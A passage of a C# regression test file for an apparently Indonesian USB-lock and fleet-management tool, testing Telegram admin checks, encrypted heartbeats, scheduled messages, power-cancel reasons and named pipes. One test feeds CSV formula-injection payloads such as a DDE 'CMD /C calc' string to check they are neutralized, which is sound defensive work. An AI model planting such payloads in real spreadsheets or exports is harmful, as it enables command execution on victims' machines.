                        Environment.Exit(457);
                    }
                }
                foreach (System.Text.RegularExpressions.Match m457 in rxCb.Matches(ahM + bcM + hpM))
                {
                    if (System.Text.Encoding.UTF8.GetByteCount(m457.Groups[1].Value) > 64)
                    {
                        Console.Error.WriteLine("T457.d failed: callback_data exceeded 64 bytes: " + m457.Groups[1].Value);
                        Environment.Exit(457);
                    }
                }

                // Pending input isolation & consume
                iso.SetTelegramPendingInput("1001", "501", "SEARCH", "", 60);
                iso.SetTelegramPendingInput("1001", "502", "MSG_GRP", "LAB", 60);
                string pm1, pt1, pm2, pt2;
                if (!iso.TryConsumeTelegramPendingInput("1001", "501", out pm1, out pt1) || pm1 != "SEARCH" ||
                    iso.TryConsumeTelegramPendingInput("1001", "501", out pm1, out pt1) ||
                    !iso.TryConsumeTelegramPendingInput("1001", "502", out pm2, out pt2) || pm2 != "MSG_GRP" || pt2 != "LAB")
                {
                    Console.Error.WriteLine("T457.e failed: PendingTgInput isolation/consume mismatch");
                    Environment.Exit(457);
                }
                string pxAct, pxA1, pxA2; bool pxOth;
                if (!UsbEngine.ParseTelegramCallbackData("PX:VCFK:CANCEL", "VCFK", out pxAct, out pxA1, out pxA2, out pxOth) ||
                    pxAct != "PX" || pxA1 != "CANCEL")
                {
                    Console.Error.WriteLine("T457.f failed: PX:CANCEL callback parse mismatch");
                    Environment.Exit(457);
                }
                // Authorized Admin Private DM check (fail-closed for empty list, strangers, unauthorized groups, mismatched chat!=from)
                if (!UsbEngine.IsAuthorizedTelegramAdminPrivateChat("612345678, 987654321", "987654321", "private", "987654321") ||
                    UsbEngine.IsAuthorizedTelegramAdminPrivateChat("612345678, 987654321", "555555555", "private", "555555555") ||
                    UsbEngine.IsAuthorizedTelegramAdminPrivateChat("", "987654321", "private", "987654321") ||
                    UsbEngine.IsAuthorizedTelegramAdminPrivateChat("612345678, 987654321", "-100999888", "supergroup", "987654321") ||
                    UsbEngine.IsAuthorizedTelegramAdminPrivateChat("612345678, 987654321", "612345678", "private", "987654321") ||
                    UsbEngine.IsAuthorizedTelegramAdminPrivateChat("malformed_abc", "987654321", "private", "987654321"))
                {
                    Console.Error.WriteLine("T457.g failed: IsAuthorizedTelegramAdminPrivateChat security invariant mismatch");
                    Environment.Exit(457);
                }
                // T457.h: No-groups HOME -> ALL fallback + CoordinatorSelf detail hides PWRMENU + Admin DM-only status badge + malformed DecryptHubPolicyPayload fail-closed + 64B check on stHomeM457
                List<FleetNodeRecord> noGrp457 = new List<FleetNodeRecord> {
                    new FleetNodeRecord { DeviceId = "NG457A", MachineName = "PC-A", Status = "Approved", LastSeenUnix = now457, LiveMode = "Full" }
                };
                string ngH457, ngM457, selfH457, selfM457;
                FleetHubServer.BuildPaginatedFleetDashboard(noGrp457, "HOME", "", 1, now457, out ngH457, out ngM457);
                FleetHubServer.BuildHubNodeDetailPanel(nodes457[0], now457, false, out selfH457, out selfM457);
                if (ngM457.IndexOf("FD:NG457A", StringComparison.Ordinal) < 0 || selfM457.IndexOf(":PWRMENU", StringComparison.Ordinal) >= 0)
                {
                    Console.Error.WriteLine("T457.h1 failed: no-groups HOME fallback or CoordinatorSelf PWRMENU check failed");
                    Environment.Exit(457);
                }
                DashboardState dmBadgeDs = new DashboardState { FleetRole = "Coordinator", TelegramBotToken = "123:TOK", TelegramChatId = "", TelegramAdminIds = "987654321", TelegramRemoteEnabled = true, TelegramPollHealthy = true, TelegramBotUsername = "MyBot" };
                string dmSev, dmTip;
                if (MainWindow.FormatBotStatusBadgeTextForTest(dmBadgeDs, out dmSev, out dmTip).IndexOf("Belum Diatur", StringComparison.Ordinal) >= 0)
                {
                    Console.Error.WriteLine("T457.h2 failed: Admin DM-only setup misreported as Bot Belum Diatur");
                    Environment.Exit(457);
                }
                if (!string.IsNullOrEmpty(FleetCrypto.DecryptHubPolicyPayload("KEY457", "DPUL3P2:!!!NOT_BASE64!!!")) ||
                    !string.IsNullOrEmpty(FleetCrypto.DecryptHubPolicyPayload("KEY457", "DPUL3P2:" + Convert.ToBase64String(new byte[50]))))
                {
                    Console.Error.WriteLine("T457.h3 failed: DecryptHubPolicyPayload did not fail closed on malformed payload");
                    Environment.Exit(457);
                }
                foreach (System.Text.RegularExpressions.Match sm457 in rxCb.Matches(stHomeM457 + ngM457 + selfM457))
                {
                    if (System.Text.Encoding.UTF8.GetByteCount(sm457.Groups[1].Value) > 64) Environment.Exit(457);
                }
            }

            // Test 458 (v4.3.7 Deep Audit): Outbound Admin DM target resolution, RequestEnrollmentNow non-mutation on empty creds,
            // CSV formula injection neutralization, backward clock-jump lockout clamp, quarantine 200-entry disk eviction,
            // /batal in IsSafeReadOnlyHubCommand, and encrypted DPUL3P2: LAN heartbeat + plaintext legacy compatibility!
            {
                List<string> dmTgt1 = UsbEngine.ResolveOutboundTelegramTargetChats("-10012345", "111111,222222");
                List<string> dmTgt2 = UsbEngine.ResolveOutboundTelegramTargetChats("", "111111, 222222, 111111");
                List<string> dmTgt3 = UsbEngine.ResolveOutboundTelegramTargetChats("", "");
                if (dmTgt1.Count != 1 || dmTgt1[0] != "-10012345" ||
                    dmTgt2.Count != 2 || dmTgt2[0] != "111111" || dmTgt2[1] != "222222" ||
                    dmTgt3.Count != 0 ||
                    !UsbEngine.IsSafeReadOnlyHubCommand("/batal", "group") ||
                    !UsbEngine.IsSafeReadOnlyHubCommand("/cancel", "private"))
                {
                    Console.Error.WriteLine("T458.a failed: ResolveOutboundTelegramTargetChats or /batal safe-check mismatch");
                    Environment.Exit(458);
                }
                // CSV formula injection neutralization (CWE-1236)
                if (UsbEngine.CsvCellForTest("=CMD|' /C calc'!A0") != "\"'=CMD|' /C calc'!A0\"" ||
                    UsbEngine.CsvCellForTest("+1+1") != "\"'+1+1\"" ||
                    UsbEngine.CsvCellForTest("@SUM(A1:A2)") != "\"'@SUM(A1:A2)\"" ||
                    UsbEngine.CsvCellForTest("-cmd") != "\"'-cmd\"" ||
                    UsbEngine.CsvCellForTest("-") != "\"-\"" ||
                    UsbEngine.CsvCellForTest("-42.5") != "\"-42.5\"" ||
                    UsbEngine.CsvCellForTest("SanDisk Ultra") != "\"SanDisk Ultra\"")
                {
                    Console.Error.WriteLine("T458.b failed: CsvCell formula neutralization mismatch");
                    Environment.Exit(458);
                }
                // Backward clock-jump lockout clamp + DateTime.MaxValue safety
                bool needClamp1, needClamp2, needClamp3;
                int remClamped = UsbEngine.ComputeSafeLockoutRemainingSecondsForTest(DateTime.UtcNow.AddHours(48).Ticks.ToString(), out needClamp1);
                int remMax = UsbEngine.ComputeSafeLockoutRemainingSecondsForTest(long.MaxValue.ToString(), out needClamp2);
                int remNormal = UsbEngine.ComputeSafeLockoutRemainingSecondsForTest(DateTime.UtcNow.AddSeconds(45).Ticks.ToString(), out needClamp3);
                if (remClamped <= 0 || remClamped > 120 || !needClamp1 || remMax != 0 || !needClamp2 || remNormal < 40 || remNormal > 50 || needClamp3)
                {
                    Console.Error.WriteLine("T458.c failed: lockout clock-jump clamp mismatch (c=" + remClamped + ", m=" + remMax + ", n=" + remNormal + ")");
                    Environment.Exit(458);
                }
                // Standalone RequestEnrollmentNow must NOT wipe EnrollmentStatus when creds are missing
                string dir458 = Path.Combine(tempDir, "t458_iso");
                Directory.CreateDirectory(dir458);
                using (UsbEngine e458 = new UsbEngine(dir458, true))
                {
                    string sec458 = Path.Combine(dir458, "config", "security.json");
                    e458.SaveFleetAndNotifyConfig("Standalone", "", "", 47821, "", "", false, false, false, false, false, "", "", "", "", false);
                    string before458 = File.ReadAllText(sec458);
                    string inf458, err458;
                    if (e458.RequestEnrollmentNow(out inf458, out err458) || string.IsNullOrEmpty(err458))
                    {
                        Console.Error.WriteLine("T458.d failed: RequestEnrollmentNow should fail on empty token/targets");
                        Environment.Exit(458);
                    }
                    if (File.ReadAllText(sec458) != before458)
                    {
                        Console.Error.WriteLine("T458.e failed: RequestEnrollmentNow mutated security.json despite missing creds");
                        Environment.Exit(458);
                    }
                    // Quarantine 200-entry cap deletes evicted .quar files on disk
                    string qDir458 = Path.Combine(dir458, "quarantine");
                    Directory.CreateDirectory(qDir458);
                    for (int qi = 0; qi < 205; qi++)
                    {
                        string qf = string.Format("q458_{0:000}.quar", qi);
                        File.WriteAllText(Path.Combine(qDir458, qf), "dummy");
                        e458.RecordQuarantineIndexEntryForTest(qf, "f.vbs", "E:\\f.vbs", "USB", 5);
                    }
                    if (Directory.GetFiles(qDir458, "*.quar").Length > 200)
                    {
                        Console.Error.WriteLine("T458.f failed: quarantine eviction left >200 .quar files on disk");
                        Environment.Exit(458);
                    }
                }
                // Encrypted DPUL3P2: Fleet LAN heartbeat round-trip + plaintext legacy Agent compatibility
                string reg458 = Path.Combine(dir458, "reg458.json");
                using (FleetHubServer hub458 = new FleetHubServer(reg458, 0, "KEY458_SECRET_9999", true, null, null, null))
                {
                    string herr458;
                    if (!hub458.Start(out herr458)) Environment.Exit(458);
                    try
                    {
                        string u458 = "http://127.0.0.1:" + hub458.BoundPort;
                        string st458, gr458, al458, ph458, er458;
                        List<FleetCommandItem> cm458;
                        bool encHbOk = FleetAgentClient.SendHeartbeat(u458, "KEY458_SECRET_9999",
                            new Dictionary<string, object> { { "deviceId", "ND458A" }, { "hwHash", "HW458A" }, { "machineName", "PC-458" }, { "version", BuildVersion.Short } },
                            out st458, out gr458, out al458, out ph458, out cm458, out er458);
                        if (!encHbOk || st458 != "Pending")
                        {
                            Console.Error.WriteLine("T458.g failed: encrypted LAN heartbeat failed -> " + er458);
                            Environment.Exit(458);
                        }
                        // Legacy plaintext JSON POST from older Agent still accepted cleanly by v4.3.7 Hub
                        string legJson = "{\"deviceId\":\"ND458B\",\"hwHash\":\"HW458B\",\"machineName\":\"PC-458B\",\"version\":\"v4.3.6\"}";
                        byte[] legBytes = System.Text.Encoding.UTF8.GetBytes(legJson);
                        string legTs = FleetCrypto.NowUnix().ToString();
                        string legNonce = FleetCrypto.GenerateNonceHex16();
                        string legSig = FleetCrypto.ComputeFleetHmacV2("KEY458_SECRET_9999", "POST", "/api/fleet/heartbeat", "ND458B", legTs, legNonce, legBytes);
                        System.Net.HttpWebRequest lreq = (System.Net.HttpWebRequest)System.Net.WebRequest.Create(u458 + "/api/fleet/heartbeat");
                        lreq.Method = "POST";
                        lreq.Timeout = 3000;
                        lreq.Headers["X-USBLock-DevId"] = "ND458B";
                        lreq.Headers["X-USBLock-HwHash"] = "HW458B";
                        lreq.Headers["X-USBLock-Ts"] = legTs;
                        lreq.Headers["X-USBLock-Nonce"] = legNonce;
                        lreq.Headers["X-USBLock-SigVer"] = "2";
                        lreq.Headers["X-USBLock-Sig"] = legSig;
                        lreq.ContentType = "application/json; charset=utf-8";
                        lreq.ContentLength = legBytes.Length;
                        using (Stream ls = lreq.GetRequestStream()) ls.Write(legBytes, 0, legBytes.Length);
                        using (System.Net.HttpWebResponse lresp = (System.Net.HttpWebResponse)lreq.GetResponse())
                        {
                            if ((int)lresp.StatusCode != 200) Environment.Exit(458);
                            using (StreamReader lsr = new StreamReader(lresp.GetResponseStream(), System.Text.Encoding.UTF8))
                            {
                                string lbody = lsr.ReadToEnd();
                                if (lbody.IndexOf("\"ok\":true", StringComparison.Ordinal) < 0) Environment.Exit(458);
                            }
                        }
                    }
                    finally { hub458.Stop(); }
                }
            }

            // Test 459 (v4.3.8 Telegram Anti-Spam): clean defaults (BootNotify=false, Webcam=false, Screenshot=true),
            // IsCleanOfflineReason skips shutdown/sleep, custom cooldown durations work, and ReadOnly scan aggregates threats
            {
                string dir459 = Path.Combine(tempDir, "t459_antispam");
                Directory.CreateDirectory(dir459);
                using (UsbEngine e459 = new UsbEngine(dir459, true))
                {
                    DashboardState ds459 = e459.GetDashboardData();
                    if (!ds459.ScreenshotOnViolation || ds459.WebcamOnViolation || ds459.BootNotifyEnabled)
                    {
                        Console.Error.WriteLine("T459.a failed: default anti-spam flags mismatch");
                        Environment.Exit(459);
                    }
                    if (!ds459.ClientPolicy.ScreenshotOnViolation || ds459.ClientPolicy.WebcamOnViolation || ds459.ClientPolicy.BootNotifyEnabled)
                    {
                        Console.Error.WriteLine("T459.b failed: ClientPolicy default anti-spam flags mismatch");
                        Environment.Exit(459);
                    }
                    if (!UsbEngine.IsCleanOfflineReason("shutdown") || !UsbEngine.IsCleanOfflineReason("sleep") ||
                        UsbEngine.IsCleanOfflineReason("") || UsbEngine.IsCleanOfflineReason("timeout"))
                    {
                        Console.Error.WriteLine("T459.c failed: IsCleanOfflineReason mismatch");
                        Environment.Exit(459);
                    }
                    if (!e459.ShouldEmitCooldownAlert("T459_KEY", 60.0) || e459.ShouldEmitCooldownAlert("T459_KEY", 60.0))
                    {
                        Console.Error.WriteLine("T459.d failed: ShouldEmitCooldownAlert 60s dedup mismatch");
                        Environment.Exit(459);
                    }
                }
            }

            // Test 460 (v4.4.0 Scheduled Screen Messages & 2-Way Reply E2E):
            // multi-time normalization, multi-slot dedup + midnight wrap, local + client policy + group + backup round-trip,
            // EnforceActiveLocksPass autonomous trigger + non-refire, and Agent -> Hub USER_REPLY delivery + LastScreenMsgReplyChatId tracking
            {
                string fmt460;
                if (!UsbEngine.TryNormalizeMsgScheduleTimesCsv("16:50, 08:00, 16:50", out fmt460) || fmt460 != "08:00, 16:50")
                {
                    Console.Error.WriteLine("T460.a failed: multi-time normalization mismatch -> " + fmt460);
                    Environment.Exit(460);
                }
                if (UsbEngine.TryNormalizeMsgScheduleTimesCsv("08:00, 99:00", out fmt460) ||
                    UsbEngine.TryNormalizeMsgScheduleTimesCsv("08:00,09:00,10:00,11:00,12:00,13:00,14:00", out fmt460))
                {
                    Console.Error.WriteLine("T460.b failed: invalid or >6 times must be rejected");
                    Environment.Exit(460);
                }

                // Multi-slot evaluation + dedup + midnight wrap
                Dictionary<string, object> mCfg460 = new Dictionary<string, object>();
                mCfg460["MsgScheduleEnabled"] = true;
                mCfg460["MsgScheduleDays"] = "1,2,3,4,5";
                mCfg460["MsgScheduleTime"] = "08:00, 23:59";
                mCfg460["MsgScheduleText"] = "Pengingat harian";
                mCfg460["MsgScheduleLastRunKey"] = "";
                string rk460, body460, tm460;
                DateTime mon0800 = new DateTime(2026, 12, 7, 8, 0, 0); // Monday
                if (!UsbEngine.EvaluateMsgScheduleDue(mCfg460, mon0800, out rk460, out body460, out tm460) || tm460 != "08:00")
                {
                    Console.Error.WriteLine("T460.c failed: first slot 08:00 should trigger");
                    Environment.Exit(460);
                }
                mCfg460["MsgScheduleLastRunKey"] = UsbEngine.AppendMsgScheduleRunKey("", rk460);
                if (UsbEngine.EvaluateMsgScheduleDue(mCfg460, mon0800.AddMinutes(1), out rk460, out body460, out tm460))
                {
                    Console.Error.WriteLine("T460.d failed: slot 08:00 must not re-fire after runKey recorded");
                    Environment.Exit(460);
                }
                // Midnight wraparound: 23:59 on Monday polled at 00:00 Tuesday
                DateTime tue0000 = new DateTime(2026, 12, 8, 0, 0, 0);
                if (!UsbEngine.EvaluateMsgScheduleDue(mCfg460, tue0000, out rk460, out body460, out tm460) || tm460 != "23:59")
                {
                    Console.Error.WriteLine("T460.e failed: midnight wrap slot 23:59 should trigger at 00:00");
                    Environment.Exit(460);
                }
                // Sunday excluded
                DateTime sun0800 = new DateTime(2026, 12, 6, 8, 0, 0);
                if (UsbEngine.EvaluateMsgScheduleDue(mCfg460, sun0800, out rk460, out body460, out tm460))
                {
                    Console.Error.WriteLine("T460.f failed: inactive day Sunday must not trigger");
                    Environment.Exit(460);
                }

                string dir460 = Path.Combine(tempDir, "t460_msgsched");
                Directory.CreateDirectory(dir460);
                using (UsbEngine e460 = new UsbEngine(dir460, true))
                {
                    DateTime now460 = DateTime.Now;
                    int isoToday460 = ((int)now460.DayOfWeek == 0) ? 7 : (int)now460.DayOfWeek;
                    string nowHm460 = now460.ToString("HH:mm");
                    e460.SaveMsgScheduleConfig(true, isoToday460.ToString(), nowHm460, "Simpan dokumen sekarang");
                    DashboardState ds460 = e460.GetDashboardData();
                    if (!ds460.MsgScheduleEnabled || ds460.MsgScheduleTime != nowHm460 || ds460.MsgScheduleText != "Simpan dokumen sekarang")
                    {
                        Console.Error.WriteLine("T460.g failed: SaveMsgScheduleConfig persistence mismatch");
                        Environment.Exit(460);
                    }
                    EnforcementResult er1 = e460.EnforceActiveLocksPass();
                    EnforcementResult er2 = e460.EnforceActiveLocksPass();
                    if (!er1.MsgScheduleTriggered || er2.MsgScheduleTriggered)
                    {
                        Console.Error.WriteLine("T460.h failed: EnforceActiveLocksPass MsgSchedule trigger/dedup mismatch");
                        Environment.Exit(460);
                    }

                    // ClientPolicy Default + custom group + backup/restore round-trip (Coordinator mode)
                    e460.SaveFleetAndNotifyConfig("Coordinator", "SRV-460", "LAB-1", 47821, "", "KEY460_SRV_1234", false, true, false, false, true, "", "", "");
                    e460.SaveClientPolicyMsgSchedule(true, "1,2,3,4,5", "09:00, 16:45", "Pesan Default Klien");
                    e460.EnableGroupClientPolicy("KASIR");
                    e460.SaveClientPolicyMsgSchedule("KASIR", true, "1,2,3,4,5,6", "21:00", "Tutup kasir segera", false);
                    DashboardState dsCp460 = e460.GetDashboardData();
                    if (!dsCp460.ClientPolicy.MsgScheduleEnabled || dsCp460.ClientPolicy.MsgScheduleTime != "09:00, 16:45" ||
                        !dsCp460.GroupClientPolicies.ContainsKey("KASIR") || dsCp460.GroupClientPolicies["KASIR"].MsgScheduleText != "Tutup kasir segera")
                    {
                        Console.Error.WriteLine("T460.i failed: ClientPolicy Default/Group MsgSchedule mismatch");
                        Environment.Exit(460);
                    }
                    string bak460 = Path.Combine(dir460, "bak460.usblock");
                    e460.ExportConfigFile(bak460, "Pass460!");
                    string dir460Imp = Path.Combine(tempDir, "t460_imp");
                    Directory.CreateDirectory(dir460Imp);
                    using (UsbEngine e460Imp = new UsbEngine(dir460Imp, true))
                    {
                        e460Imp.ImportConfigFile(bak460, "Pass460!");
                        DashboardState dsImp460 = e460Imp.GetDashboardData();
                        if (!dsImp460.MsgScheduleEnabled || dsImp460.MsgScheduleText != "Simpan dokumen sekarang" ||
                            !dsImp460.ClientPolicy.MsgScheduleEnabled || dsImp460.ClientPolicy.MsgScheduleText != "Pesan Default Klien" ||
                            !dsImp460.GroupClientPolicies.ContainsKey("KASIR") || dsImp460.GroupClientPolicies["KASIR"].MsgScheduleText != "Tutup kasir segera")
                        {
                            Console.Error.WriteLine("T460.j failed: .usblock export/import did not preserve MsgSchedule");
                            Environment.Exit(460);
                        }
                    }
                }

                // Agent -> Hub USER_REPLY end-to-end delivery + LastScreenMsgReplyChatId tracking
                string reg460 = Path.Combine(dir460, "reg460.json");
                string capturedReplyBody = string.Empty;
                string capturedLastChat = string.Empty;
                System.Threading.ManualResetEvent replyEv460 = new System.Threading.ManualResetEvent(false);
                using (FleetHubServer hub460 = new FleetHubServer(reg460, 0, "KEY460_SECRET_9999", true, null,
                    delegate(FleetNodeRecord n460, string et460, string tt460, string bd460, string rq460, byte[] s460, byte[] c460)
                    {
                        if (et460 == "USER_REPLY")
                        {
                            capturedReplyBody = bd460 ?? string.Empty;
                            capturedLastChat = n460 != null ? (n460.LastScreenMsgReplyChatId ?? string.Empty) : string.Empty;
                            replyEv460.Set();
                        }
                    }, null))
                {
                    string herr460;
                    if (!hub460.Start(out herr460)) Environment.Exit(460);
                    try
                    {
                        string u460 = "http://127.0.0.1:" + hub460.BoundPort;
                        string dir460Ag = Path.Combine(tempDir, "t460_agent");
                        Directory.CreateDirectory(dir460Ag);
                        using (UsbEngine ag460 = new UsbEngine(dir460Ag, true))
                        {
                            ag460.SaveFleetAndNotifyConfig("Agent", "PC-460", "LAB-1", 47821, u460, "KEY460_SECRET_9999", false, true, false, false, true, "", "", "");
                            string agDevId = ag460.GetLocalDeviceUniqueId();
                            string agHw = ag460.ComputeLocalHardwareFingerprint();
                            string prevHw460 = FleetAgentClient.LocalHardwareHash;
                            FleetAgentClient.LocalHardwareHash = agHw;
                            try
                            {
                            string st460, gr460, al460, ph460, er460;
                            List<FleetCommandItem> cm460;
                            if (!FleetAgentClient.SendHeartbeat(u460, "KEY460_SECRET_9999",
                                new Dictionary<string, object> { { "deviceId", agDevId }, { "hwHash", agHw }, { "machineName", "PC-460" }, { "version", BuildVersion.Short } },
                                out st460, out gr460, out al460, out ph460, out cm460, out er460))
                            {
                                Console.Error.WriteLine("T460.k failed: agent heartbeat failed");
                                Environment.Exit(460);
                            }
                            FleetNodeRecord app460;
                            if (!hub460.ApproveNode(agDevId, string.Empty, out app460)) Environment.Exit(460);
                            FleetNodeRecord mNode460;
                            bool isSelf460;
                            if (!hub460.QueueCommandToExactDeviceId(agDevId, "SCREEN_MSG", "Halo dari Admin", "", "777888999", out mNode460, out isSelf460))
                            {
                                Console.Error.WriteLine("T460.l failed: EnqueueCommandForDevice SCREEN_MSG failed");
                                Environment.Exit(460);
                            }
                            bool repSent = ag460.HandleUserBroadcastReply("Siap Pak, sudah kami simpan!", "Halo dari Admin", "");
                            if (!repSent || !replyEv460.WaitOne(4000))
                            {
                                Console.Error.WriteLine("T460.m failed: HandleUserBroadcastReply Agent->Hub did not arrive");
                                Environment.Exit(460);
                            }
                            if (capturedReplyBody.IndexOf("Siap Pak, sudah kami simpan!", StringComparison.Ordinal) < 0 || capturedLastChat != "777888999")
                            {
                                Console.Error.WriteLine("T460.n failed: reply payload or LastScreenMsgReplyChatId mismatch -> " + capturedLastChat);
                                Environment.Exit(460);
                            }
                            }
                            finally { FleetAgentClient.LocalHardwareHash = prevHw460; }
                        }
                    }
                    finally { hub460.Stop(); }
                }
                replyEv460.Close();
            }

            // Test 461 (v4.4.1 Scheduled Power Cancel With Mandatory Reason):
            // validates mandatory reason rules, rejects empty/weak reason, aborts scheduled power cleanly,
            // logs POWER_USER_CANCEL, and delivers Agent -> Hub POWER_CANCEL alert with reason
            {
                string cr461, ce461;
                if (UsbEngine.TryValidatePowerCancelReason("", out cr461, out ce461) ||
                    UsbEngine.TryValidatePowerCancelReason("   abc  ", out cr461, out ce461) ||
                    UsbEngine.TryValidatePowerCancelReason("......", out cr461, out ce461) ||
                    UsbEngine.TryValidatePowerCancelReason("aaaaa", out cr461, out ce461))
                {
                    Console.Error.WriteLine("T461.a failed: weak or empty cancel reason must be rejected");
                    Environment.Exit(461);
                }
                if (!UsbEngine.TryValidatePowerCancelReason("  Masih mengerjakan\nlaporan bulanan  ", out cr461, out ce461) ||
                    cr461 != "Masih mengerjakan laporan bulanan")
                {
                    Console.Error.WriteLine("T461.b failed: valid cancel reason normalization mismatch -> " + cr461);
                    Environment.Exit(461);
                }

                string dir461 = Path.Combine(tempDir, "t461_pwrcancel");
                Directory.CreateDirectory(dir461);
                string reg461 = Path.Combine(dir461, "reg461.json");
                string capturedCancelBody = string.Empty;
                System.Threading.ManualResetEvent cancelEv461 = new System.Threading.ManualResetEvent(false);
                using (FleetHubServer hub461 = new FleetHubServer(reg461, 0, "KEY461_SECRET_8888", true, null,
                    delegate(FleetNodeRecord n461, string et461, string tt461, string bd461, string rq461, byte[] s461, byte[] c461)
                    {
                        if (et461 == "POWER_CANCEL")
                        {
                            capturedCancelBody = bd461 ?? string.Empty;
                            cancelEv461.Set();
                        }
                    }, null))
                {
                    string herr461;
                    if (!hub461.Start(out herr461)) Environment.Exit(461);
                    try
                    {
                        string u461 = "http://127.0.0.1:" + hub461.BoundPort;
                        string dir461Ag = Path.Combine(tempDir, "t461_agent");
                        Directory.CreateDirectory(dir461Ag);
                        using (UsbEngine ag461 = new UsbEngine(dir461Ag, true))
                        {
                            ag461.SaveFleetAndNotifyConfig("Agent", "PC-461", "LAB-1", 47821, u461, "KEY461_SECRET_8888", false, true, false, false, true, "", "", "");
                            string agDevId461 = ag461.GetLocalDeviceUniqueId();
                            string agHw461 = ag461.ComputeLocalHardwareFingerprint();
                            string prevHw461 = FleetAgentClient.LocalHardwareHash;
                            FleetAgentClient.LocalHardwareHash = agHw461;
                            try
                            {
                            string st461, gr461, al461, ph461, er461;
                            List<FleetCommandItem> cm461;
                            if (!FleetAgentClient.SendHeartbeat(u461, "KEY461_SECRET_8888",
                                new Dictionary<string, object> { { "deviceId", agDevId461 }, { "hwHash", agHw461 }, { "machineName", "PC-461" }, { "version", BuildVersion.Short } },
                                out st461, out gr461, out al461, out ph461, out cm461, out er461))
                            {
                                Console.Error.WriteLine("T461.c failed: agent heartbeat failed");
                                Environment.Exit(461);
                            }
                            FleetNodeRecord app461;
                            if (!hub461.ApproveNode(agDevId461, string.Empty, out app461)) Environment.Exit(461);

                            // Reject weak reason without cancelling
                            if (ag461.HandleUserCancelPowerSchedule("Shutdown", "no", "Jadwal otomatis 17:30"))
                            {
                                Console.Error.WriteLine("T461.d failed: short reason should return false");
                                Environment.Exit(461);
                            }
                            // Valid reason cancels & notifies Hub
                            bool cOk = ag461.HandleUserCancelPowerSchedule("Shutdown", "Lembur rekap data akhir bulan", "Jadwal otomatis 17:30");
                            if (!cOk || !cancelEv461.WaitOne(4000))
                            {
                                Console.Error.WriteLine("T461.e failed: HandleUserCancelPowerSchedule did not deliver POWER_CANCEL to Hub");
                                Environment.Exit(461);
                            }
                            if (capturedCancelBody.IndexOf("Lembur rekap data akhir bulan", StringComparison.Ordinal) < 0 ||
                                capturedCancelBody.IndexOf("Matikan PC", StringComparison.Ordinal) < 0)
                            {
                                Console.Error.WriteLine("T461.f failed: POWER_CANCEL body mismatch -> " + capturedCancelBody);
                                Environment.Exit(461);
                            }
                            bool foundCancelLog461 = false;
                            foreach (LogEntryItem le461 in ag461.GetDashboardData().LogEntries)
                            {
                                if (le461 != null && le461.Badge == "BATAL DAYA" &&
                                    le461.Message != null && le461.Message.IndexOf("Lembur rekap data akhir bulan", StringComparison.Ordinal) >= 0)
                                {
                                    foundCancelLog461 = true;
                                    break;
                                }
                            }
                            if (!foundCancelLog461)
                            {
                                Console.Error.WriteLine("T461.g failed: POWER_USER_CANCEL local log missing cancel reason");
                                Environment.Exit(461);
                            }
                            }
                            finally { FleetAgentClient.LocalHardwareHash = prevHw461; }
                        }
                    }
                    finally { hub461.Stop(); }
                }
                cancelEv461.Close();
            }

            // Test 462 (v4.4.2 Audit Hardening Regressions):
            // 1. Non-generic ClientDuplexRights (0x00100083) strict subset of SDDL 0x0012019B + live loopback duplex pipe round-trip
            // 2. Stale expectedCancelSeq cannot cancel newer POWER_CMD
            // 3. TryClaimScheduleRunKeyAtomic strictly claims once across exact & multi-slot CSV keys
            // 4. LastScreenMsgReplyChatId persists across Hub stop/reload from disk
            // 5. NormalizeBoundedTelegramAgentBody collapses 1998 blank lines to <=6 lines & bounded chars
            // 6. ImportConfigFile preserves local MsgScheduleLastRunKey on Standalone
            {
                uint reqMask462 = (uint)IntrusionCaptureHelper.ClientDuplexRights;
                if ((reqMask462 & ~0x0012019BU) != 0U || (reqMask462 & 0x00000004U) != 0U)
                {
                    Console.Error.WriteLine("T462.a failed: ClientDuplexRights must be strict subset of 0x0012019B without FILE_CREATE_PIPE_INSTANCE");
                    Environment.Exit(462);
                }
                // Live loopback duplex pipe test with BuildReplyDuplexPipeSddl for current user SID
                string curSid462 = System.Security.Principal.WindowsIdentity.GetCurrent().User.Value;
                string sddl462 = IntrusionCaptureHelper.BuildReplyDuplexPipeSddl(curSid462);
                string pName462 = "Daysproject_USBLock_MsgReply_" + Guid.NewGuid().ToString("N");
                using (Microsoft.Win32.SafeHandles.SafePipeHandle ph462 = NativeWin32.CreateHardenedDuplexPipeHandle(pName462, sddl462))
                {
                    if (ph462 == null || ph462.IsInvalid)
                    {
                        Console.Error.WriteLine("T462.b failed: CreateHardenedDuplexPipeHandle failed");
                        Environment.Exit(462);
                    }
                    string recvLine462 = string.Empty;
                    System.Threading.ManualResetEvent srvDone462 = new System.Threading.ManualResetEvent(false);
                    System.Threading.Thread srvThr462 = new System.Threading.Thread(delegate()
                    {
                        try
                        {
                            using (System.IO.Pipes.NamedPipeServerStream ps462 = new System.IO.Pipes.NamedPipeServerStream(System.IO.Pipes.PipeDirection.InOut, true, false, ph462))
                            {
                                ps462.WaitForConnection();
                                using (StreamReader sr462 = new StreamReader(ps462, System.Text.Encoding.UTF8, false, 256, true))
                                {
                                    recvLine462 = sr462.ReadLine() ?? string.Empty;
                                }
                                byte[] ok462 = System.Text.Encoding.UTF8.GetBytes("OK\n");
                                ps462.Write(ok462, 0, ok462.Length);
                                ps462.Flush();
                            }
                        }
                        catch { }
                        finally { try { srvDone462.Set(); } catch { } }
                    });
                    srvThr462.IsBackground = true;
                    srvThr462.Start();
                    bool sentPipe462 = IntrusionCaptureHelper.SendReplyOverOneShotPipe(pName462, "Halo pipe 462!");
                    bool waited462 = srvDone462.WaitOne(3000);
                    srvThr462.Join(1000);
                    if (waited462 || !srvThr462.IsAlive) srvDone462.Close();
                    if (!sentPipe462 || !recvLine462.StartsWith("REPLY:", StringComparison.Ordinal))
                    {
                        Console.Error.WriteLine("T462.c failed: loopback duplex pipe reply failed");
                        Environment.Exit(462);
                    }
                }
                // Live loopback duplex pipe test for SendPowerCancelOverOneShotPipe
                string pCancel462 = "Daysproject_USBLock_PwrCancel_" + Guid.NewGuid().ToString("N");
                using (Microsoft.Win32.SafeHandles.SafePipeHandle phCan462 = NativeWin32.CreateHardenedDuplexPipeHandle(pCancel462, sddl462))
                {
                    if (phCan462 == null || phCan462.IsInvalid)
                    {
                        Console.Error.WriteLine("T462.c2 failed: CreateHardenedDuplexPipeHandle power cancel failed");
                        Environment.Exit(462);
                    }
                    string recvCan462 = string.Empty;
                    System.Threading.ManualResetEvent canDone462 = new System.Threading.ManualResetEvent(false);
                    System.Threading.Thread canThr462 = new System.Threading.Thread(delegate()
                    {
                        try
                        {
